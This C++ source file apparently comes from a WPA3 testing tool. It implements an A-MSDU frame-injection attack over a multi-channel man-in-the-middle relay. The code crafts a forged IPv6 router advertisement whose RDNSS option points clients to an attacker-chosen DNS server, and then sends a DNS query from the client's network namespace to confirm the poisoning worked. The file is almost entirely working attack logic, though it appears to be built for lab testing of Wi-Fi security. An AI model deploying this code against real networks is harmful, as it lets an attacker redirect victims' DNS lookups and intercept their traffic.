#include "attacks/mc_mitm/amsdu/amsdu.h"
#include <array>
#include <cerrno>
#include <cstring>
#include <fcntl.h>
#include <netinet/in.h>
#include <sched.h>
#include <stdexcept>
#include <string>
#include <string_view>
#include <sys/socket.h>
#include <system_error>
#include <thread>
#include <unistd.h>
#include "attacks/mc_mitm/mc_mitm_hooks.h"
#include "logger/log.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/amsdu.h"
#include "net_parser/dot11/common.h"
#include "net_parser/icmpv6_defs.h"
#include "net_parser/ipv4_defs.h"
#include "net_parser/ipv6_defs.h"
#include "net_parser/llc_snap_defs.h"
#include "net_parser/radiotap_defs.h"

namespace wpa3_tester::amsdu {
using namespace std;
constexpr string_view RA_SOURCE_IPV6 = "fe80::1";
constexpr string_view RA_DESTINATION_IPV6 = "ff02::1";
constexpr uint16_t DNS_TRANSACTION_ID = 0x1337;
constexpr uint16_t DNS_FLAGS_RECURSION_DESIRED = 0x0100;
constexpr uint16_t DNS_QDCOUNT_ONE = 1;
constexpr uint16_t DNS_COUNT_ZERO = 0;
constexpr uint16_t DNS_TYPE_A = 1;
constexpr uint16_t DNS_CLASS_IN = 1;
constexpr uint8_t DNS_NAME_TERMINATOR = 0;
constexpr uint16_t DNS_PORT = 53;
constexpr int DNS_QUERY_DELAY_MS = 1000;
constexpr size_t DNS_QUERY_RESERVE_SIZE = 32;
constexpr array<string_view, 2> DNS_QUERY_LABELS = { "a", "test" };
constexpr size_t IPV4_MAPPED_PREFIX_SIZE = 12;
constexpr size_t IPV4_MAPPED_MARKER_SIZE = 2;
constexpr uint8_t IPV4_MAPPED_ZERO_BYTE = 0;
constexpr uint8_t IPV4_MAPPED_MARKER_BYTE = 0xff;

static vector<uint8_t> build_dns_query() {
	vector<uint8_t> query;
	query.reserve(DNS_QUERY_RESERVE_SIZE);
	const auto append_u16 = [&query](const uint16_t value) {
		const auto bytes = byte_order::to_be(value);
		query.insert(query.end(), bytes.begin(), bytes.end());
	};
	append_u16(DNS_TRANSACTION_ID);
	append_u16(DNS_FLAGS_RECURSION_DESIRED);
	append_u16(DNS_QDCOUNT_ONE);
	append_u16(DNS_COUNT_ZERO);
	append_u16(DNS_COUNT_ZERO);
	append_u16(DNS_COUNT_ZERO);
	for(const auto label: DNS_QUERY_LABELS) {
		query.push_back(static_cast<uint8_t>(label.size()));
		query.insert(query.end(), label.begin(), label.end());
	}
	query.push_back(DNS_NAME_TERMINATOR);
	append_u16(DNS_TYPE_A);
	append_u16(DNS_CLASS_IN);
	return query;
}

class AmsduHooks: public McMitmHooks {
	AmsduAttack *attack_;
public:
	explicit AmsduHooks(AmsduAttack *a):
		attack_(a) {}

	void on_client_connected(McMitm &) override { attack_->schedule_hooks(); }
};

void AmsduAttack::run(RunStatus &rs, const int timeout_sec) {
	prepare();
	set_hooks(make_unique<AmsduHooks>(this));
	McMitm::run(rs, timeout_sec);
}

void AmsduAttack::handle_rx_real_chan(const frame_raw_t &raw) {
	process_pending_hooks();
	McMitm::handle_rx_real_chan(raw);
}

void AmsduAttack::handle_rx_rogue_chan(const frame_raw_t &raw) {
	process_pending_hooks();
	McMitm::handle_rx_rogue_chan(raw);
	// client is already associated with the real AP (only channel change, no reconnection)
	// first data frame from the client on the rogue channel proves the relay is active
	if(client_state.get_state() < ClientState::GotMitm && is_client_data_frame(raw)) {
		log(LogLevel::INFO, "A-MSDU: MitM relay active, client data on rogue channel");
		client_state.update_state(ClientState::GotMitm);
		if(hooks) { hooks->on_client_connected(*this); }
	}
	process_pending_hooks();
}

void AmsduAttack::schedule_hooks() {
	if(hook_delay_ms <= 0) {
		fire_hooks();
		return;
	}
	hooks_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(hook_delay_ms);
	hooks_pending_ = true;
	log(LogLevel::INFO, "A-MSDU hooks scheduled in {} ms", hook_delay_ms);
}

void AmsduAttack::send_dns_query() {
	if(dns_sent_) { return; }
	dns_sent_ = true;
	ipv6::Address dns_addr{};
	try {
		dns_addr = ipv6::parse_address(attacker_dns_v6);
	} catch(const std::invalid_argument &) {
		log(LogLevel::ERROR, "A-MSDU: invalid attacker_dns_v6 '{}'", attacker_dns_v6);
		return;
	}
	const auto query = build_dns_query();
	bool v4mapped = true;
	for(size_t i = 0; i < IPV4_MAPPED_PREFIX_SIZE; ++i) {
		const bool marker = i + IPV4_MAPPED_MARKER_SIZE >= IPV4_MAPPED_PREFIX_SIZE;
		const uint8_t expected = marker ? IPV4_MAPPED_MARKER_BYTE : IPV4_MAPPED_ZERO_BYTE;
		if(dns_addr[i] != expected) {
			v4mapped = false;
			break;
		}
	}
	const std::string client_netns = sta[SK::netns].value_or("");
	if(client_netns.empty()) {
		log(LogLevel::WARNING, "A-MSDU: skipping DNS query, client has no netns");
		return;
	}
	const int nfd = open(("/var/run/netns/" + client_netns).c_str(), O_RDONLY | O_CLOEXEC);
	if(nfd < 0) {
		log(LogLevel::ERROR, "A-MSDU: cannot open client netns '{}': {}", client_netns, strerror(errno));
		return;
	}
	log(LogLevel::INFO, "A-MSDU: sending DNS query from client to {}", attacker_dns_v6);
	try {
		std::jthread worker([&]() {
			if(setns(nfd, CLONE_NEWNET) != 0) {
				log(LogLevel::ERROR, "A-MSDU: DNS setns '{}' failed: {}", client_netns, strerror(errno));
				return;
			}
			sockaddr_storage dst{};
			socklen_t dst_len = 0;
			int fd = -1;
			if(v4mapped) {
				fd = socket(AF_INET, SOCK_DGRAM, 0);
				if(fd < 0) {
					log(LogLevel::ERROR, "A-MSDU: DNS socket failed in netns '{}': {}", client_netns, strerror(errno));
					return;
				}
				auto *d = reinterpret_cast<sockaddr_in *>(&dst);
				d->sin_family = AF_INET;
				d->sin_port = htons(DNS_PORT);
				memcpy(&d->sin_addr, dns_addr.data() + ipv6::ADDR_LEN - ipv4::ADDR_LEN, ipv4::ADDR_LEN);
				dst_len = sizeof(sockaddr_in);
			} else {
				fd = socket(AF_INET6, SOCK_DGRAM, 0);
				if(fd < 0) {
					log(LogLevel::ERROR, "A-MSDU: DNS socket failed in netns '{}': {}", client_netns, strerror(errno));
					return;
				}
				auto *d = reinterpret_cast<sockaddr_in6 *>(&dst);
				d->sin6_family = AF_INET6;
				d->sin6_port = htons(DNS_PORT);
				memcpy(&d->sin6_addr, dns_addr.data(), ipv6::ADDR_LEN);
				dst_len = sizeof(sockaddr_in6);
			}
			const auto rc =
				sendto(fd, query.data(), query.size(), 0, reinterpret_cast<const sockaddr *>(&dst), dst_len);
			if(rc < 0) {
				log(LogLevel::ERROR,
					"A-MSDU: DNS query send failed in netns '{}' to {}: {}",
					client_netns,
					attacker_dns_v6,
					strerror(errno));
			} else {
				log(LogLevel::INFO,
					"A-MSDU: DNS query sent from client netns '{}' to {}",
					client_netns,
					attacker_dns_v6);
			}
			close(fd);
		});
	} catch(const std::system_error &e) {
		close(nfd);
		log(LogLevel::ERROR, "A-MSDU: cannot start DNS query thread: {}", e.what());
		return;
	}
	close(nfd);
}

vector<uint8_t> AmsduAttack::build_ra_subframe(const MacAddr &sa) const {
	// ICMPv6 RA broadcast subframe (LLC/SNAP IPv6 + IPv6 + RA + RDNSS)
	const ipv6::Address src_v6 = ipv6::parse_address(RA_SOURCE_IPV6);
	const ipv6::Address dst_v6 = ipv6::parse_address(RA_DESTINATION_IPV6);
	const ipv6::Address dns_v6 = ipv6::parse_address(attacker_dns_v6);
	const auto icmpv6 = icmpv6::make_router_advertisement(src_v6, dst_v6, dns_v6);
	const auto ipv6_packet =
		ipv6::make_packet(src_v6, dst_v6, ipv6::NEXT_HEADER_ICMPV6, icmpv6, icmpv6::RA_IPV6_HOP_LIMIT);
	const auto llc_ipv6 = llc_snap::to_bytes(llc_snap::HDR_IPV6);
	vector<uint8_t> sf2_data;
	sf2_data.reserve(sizeof(llc_snap::Header) + ipv6_packet.size());
	sf2_data.insert(sf2_data.end(), llc_ipv6.begin(), llc_ipv6.end());
	sf2_data.insert(sf2_data.end(), ipv6_packet.begin(), ipv6_packet.end());
	return dot11::make_amsdu_subframe(MacAddr::broadcast(), sa, sf2_data, true);
}

void AmsduAttack::process_pending_hooks() {
	const auto now = std::chrono::steady_clock::now();
	if(hooks_pending_ && now >= hooks_deadline_) {
		hooks_pending_ = false;
		fire_hooks();
	}
	if(dns_pending_ && now >= dns_deadline_) {
		dns_pending_ = false;
		send_dns_query();
	}
}

void AmsduAttack::fire_hooks() {
	perform_attack_hook();
	// give the injected RA a moment to reach the client stack
	// then simulate application DNS lookup towards the RDNSS server from the poisoned RA
	if(should_schedule_dns_probe() && !dns_sent_ && !attacker_dns_v6.empty()) {
		dns_deadline_ = std::chrono::steady_clock::now() + std::chrono::milliseconds(DNS_QUERY_DELAY_MS);
		dns_pending_ = true;
		log(LogLevel::INFO,
			"A-MSDU: scheduling DNS query from client to {} in {} ms",
			attacker_dns_v6,
			DNS_QUERY_DELAY_MS);
	}
}

bool AmsduAttack::is_client_data_frame(const frame_raw_t &raw) const {
	if(raw.size() < radiotap::RT_HDR_SIZE) { return false; }
	const uint16_t rt_len = radiotap::get_rt_len(raw);
	if(raw.size() < rt_len + sizeof(dot11::MgmtHdr)) { return false; }
	const auto *hdr = reinterpret_cast<const dot11::MgmtHdr *>(raw.data() + rt_len);
	if(hdr->type() != dot11::TYPE_DATA) { return false; }
	return hdr->addr2 == client_state.get_mac() && hdr->addr1 == ap.get(SK::mac);
}
}
